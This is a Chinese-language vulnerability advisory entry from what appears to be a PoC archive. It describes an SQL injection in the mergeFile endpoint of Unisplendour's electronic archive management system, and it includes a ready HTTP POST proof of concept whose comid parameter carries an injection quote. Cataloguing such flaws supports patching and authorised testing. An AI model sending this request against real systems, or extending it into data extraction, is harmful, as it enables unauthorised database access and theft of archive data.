---
title: 紫光电子档案管理系统 /Archive/ErecordManage/mergeFile SQL 注入漏洞
cve: ''
severity: 严重
type: AI,两高一弱2025,SQL注入
vendor: 紫光
product: 紫光电子档案管理系统
published: '2025-07-24'
poc: Public
language: http
source: https://gobysec.net/updates#Unisplendour
biupoc_url: https://poc.biu.life/ti/w8d3rSkcKiUL96fBo4WSVqz9SQrKyDUnef1uNSx0PibxH19Ix3XK4yYdXWSYSR602QiSoKY1FNnOQIOvEoeGEfk2C_uQjwbCjU8WAaskcMa9eIXyTiDCq7PCbbTf8XH5Dw8OWx3Mm6S4WcM
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%B4%AB%E5%85%89%E7%94%B5%E5%AD%90%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E7%B4%AB%E5%85%89%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FmergeFile%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3417138.html
- https://www.ddpoc.com/DVB-2024-8487.html
- https://github.com/adysec/POC/blob/main/wpoc/%E7%B4%AB%E5%85%89%E7%94%B5%E5%AD%90%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E7%B4%AB%E5%85%89%E7%94%B5%E5%AD%90%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FselectFileRemote%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3168243.html
---

# 紫光电子档案管理系统 /Archive/ErecordManage/mergeFile SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/w8d3rSkcKiUL96fBo4WSVqz9SQrKyDUnef1uNSx0PibxH19Ix3XK4yYdXWSYSR602QiSoKY1FNnOQIOvEoeGEfk2C_uQjwbCjU8WAaskcMa9eIXyTiDCq7PCbbTf8XH5Dw8OWx3Mm6S4WcM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：AI,两高一弱2025,SQL注入
- **影响产品**：紫光电子档案管理系统
- **收录日期**：2025-07-24
- **PoC 状态**：Public

## 描述

紫光电子档案管理系统的 /Archive/ErecordManage/mergeFile 接口存在SQL注入漏洞，攻击者可以通过构造恶意的SQL语句，获取数据库中的敏感信息，甚至可能导致数据库被完全控制。

## PoC

```http
POST /Archive/ErecordManage/mergeFile HTTP/1.1
Host: 
Accept: text/html, image/gif, image/jpeg, *; q=.2, */*; q=.2
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 31
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.6422.112 Safari/537.36

userID=admin&fondsid=1&comid=1'
```

独立文件：[`pocs/2025/2025_紫光电子档案管理系统-archive-erecordmanage-mergefile-sql-注入漏洞.http`](../../pocs/2025/2025_紫光电子档案管理系统-archive-erecordmanage-mergefile-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Unisplendour
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%B4%AB%E5%85%89%E7%94%B5%E5%AD%90%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E7%B4%AB%E5%85%89%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FmergeFile%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3417138.html
- https://www.ddpoc.com/DVB-2024-8487.html
- https://github.com/adysec/POC/blob/main/wpoc/%E7%B4%AB%E5%85%89%E7%94%B5%E5%AD%90%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E7%B4%AB%E5%85%89%E7%94%B5%E5%AD%90%E6%A1%A3%E6%A1%88%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FselectFileRemote%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3168243.html
